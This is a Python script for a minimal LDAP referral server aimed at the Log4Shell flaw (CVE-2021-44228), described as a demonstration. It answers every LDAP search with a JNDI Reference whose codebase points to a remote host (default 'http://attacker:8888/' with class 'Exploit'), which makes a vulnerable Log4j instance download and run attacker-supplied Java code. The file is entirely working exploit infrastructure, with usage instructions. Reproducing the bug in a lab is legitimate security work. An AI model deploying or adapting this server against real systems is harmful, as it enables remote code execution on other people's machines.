#!/usr/bin/env python3
"""
Minimal LDAP referral server for Log4Shell (CVE-2021-44228) demonstration.

Responds to any LDAP search request with a JNDI Reference pointing
to a remote codebase URL, causing the vulnerable Log4j instance to
download and execute a remote Java class.

Usage: python3 ldap_server.py <codebase_url> <class_name> [port]
Example: python3 ldap_server.py "http://attacker:8888/" "Exploit" 1389
"""

import socket
import sys
import threading


def ber_length(length):
    """Encode length in BER (Basic Encoding Rules) format."""
    if length < 0x80:
        return bytes([length])
    elif length < 0x100:
        return bytes([0x81, length])
    elif length < 0x10000:
        return bytes([0x82, (length >> 8) & 0xFF, length & 0xFF])
    else:
        return bytes([0x83, (length >> 16) & 0xFF,
                      (length >> 8) & 0xFF, length & 0xFF])


def ber_tlv(tag, value):
    """Encode a Tag-Length-Value triplet in BER format."""
    if isinstance(value, str):
        value = value.encode("utf-8")
    return bytes([tag]) + ber_length(len(value)) + value


def ber_integer(value):
    """Encode an integer in BER format."""
    if value == 0:
        return ber_tlv(0x02, bytes([0]))
    result = []
    temp = value
    while temp > 0:
        result.insert(0, temp & 0xFF)
        temp >>= 8
    if result[0] & 0x80:
        result.insert(0, 0)
    return ber_tlv(0x02, bytes(result))


def parse_ber_length(data, pos):
    """Parse a BER-encoded length field."""
    if data[pos] < 0x80:
        return data[pos], pos + 1
    num_bytes = data[pos] & 0x7F
    length = 0
    for i in range(num_bytes):
        length = (length << 8) | data[pos + 1 + i]
    return length, pos + 1 + num_bytes


def parse_ldap_message(data):
    """Extract message ID and operation tag from an LDAP message."""
    try:
        pos = 0
        if data[pos] != 0x30:
            return None, None
        pos += 1
        _, pos = parse_ber_length(data, pos)

        if data[pos] != 0x02:
            return None, None
        pos += 1
        id_len, pos = parse_ber_length(data, pos)
        msg_id = int.from_bytes(data[pos:pos + id_len], byteorder="big")
        pos += id_len

        op_tag = data[pos]
        return msg_id, op_tag
    except (IndexError, ValueError):
        return None, None


def make_bind_response(msg_id):
    """Create an LDAP BindResponse with resultCode=success."""
    result_code = ber_tlv(0x0A, bytes([0]))  # ENUMERATED success(0)
    matched_dn = ber_tlv(0x04, b"")
    diagnostic = ber_tlv(0x04, b"")
    bind_resp = ber_tlv(0x61, result_code + matched_dn + diagnostic)
    return ber_tlv(0x30, ber_integer(msg_id) + bind_resp)


def make_search_result_entry(msg_id, codebase, classname):
    """Create an LDAP SearchResultEntry containing a JNDI Reference."""
    def encode_attr(name, *values):
        attr_name = ber_tlv(0x04, name)
        vals = b"".join(ber_tlv(0x04, v) for v in values)
        attr_set = ber_tlv(0x31, vals)
        return ber_tlv(0x30, attr_name + attr_set)

    dn = ber_tlv(0x04, "dc=example,dc=com")
    attrs = (
        encode_attr("javaClassName", classname) +
        encode_attr("javaCodeBase", codebase) +
        encode_attr("objectClass", "javaNamingReference") +
        encode_attr("javaFactory", classname)
    )
    attributes = ber_tlv(0x30, attrs)
    entry = ber_tlv(0x64, dn + attributes)  # APPLICATION 4
    return ber_tlv(0x30, ber_integer(msg_id) + entry)


def make_search_result_done(msg_id):
    """Create an LDAP SearchResultDone with resultCode=success."""
    result_code = ber_tlv(0x0A, bytes([0]))
    matched_dn = ber_tlv(0x04, b"")
    diagnostic = ber_tlv(0x04, b"")
    done = ber_tlv(0x65, result_code + matched_dn + diagnostic)  # APPLICATION 5
    return ber_tlv(0x30, ber_integer(msg_id) + done)


def handle_client(conn, addr, codebase, classname):
    """Handle a single LDAP client connection."""
    print(f"[LDAP] Connection from {addr[0]}:{addr[1]}")
    try:
        while True:
            data = conn.recv(4096)
            if not data:
                break

            msg_id, op_tag = parse_ldap_message(data)
            if msg_id is None:
                continue

            if op_tag == 0x60:  # BindRequest
                print(f"[LDAP] BindRequest (msgid={msg_id})")
                conn.sendall(make_bind_response(msg_id))

            elif op_tag == 0x63:  # SearchRequest
                print(f"[LDAP] SearchRequest (msgid={msg_id})")
                print(f"[LDAP]   -> Sending reference: {codebase}{classname}.class")
                conn.sendall(make_search_result_entry(msg_id, codebase, classname))
                conn.sendall(make_search_result_done(msg_id))

            elif op_tag == 0x42:  # UnbindRequest
                print(f"[LDAP] UnbindRequest (msgid={msg_id})")
                break

            else:
                print(f"[LDAP] Unknown op 0x{op_tag:02x} (msgid={msg_id})")

    except Exception as e:
        print(f"[LDAP] Error handling {addr[0]}:{addr[1]}: {e}")
    finally:
        conn.close()
        print(f"[LDAP] Closed connection from {addr[0]}:{addr[1]}")


def main():
    codebase = sys.argv[1] if len(sys.argv) > 1 else "http://attacker:8888/"
    classname = sys.argv[2] if len(sys.argv) > 2 else "Exploit"
    port = int(sys.argv[3]) if len(sys.argv) > 3 else 1389

    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    sock.bind(("0.0.0.0", port))
    sock.listen(5)

    print(f"[LDAP] Listening on 0.0.0.0:{port}")
    print(f"[LDAP] Codebase: {codebase}")
    print(f"[LDAP] Class: {classname}")

    try:
        while True:
            conn, addr = sock.accept()
            t = threading.Thread(
                target=handle_client,
                args=(conn, addr, codebase, classname),
                daemon=True
            )
            t.start()
    except KeyboardInterrupt:
        print("\n[LDAP] Shutting down")
    finally:
        sock.close()


if __name__ == "__main__":
    main()
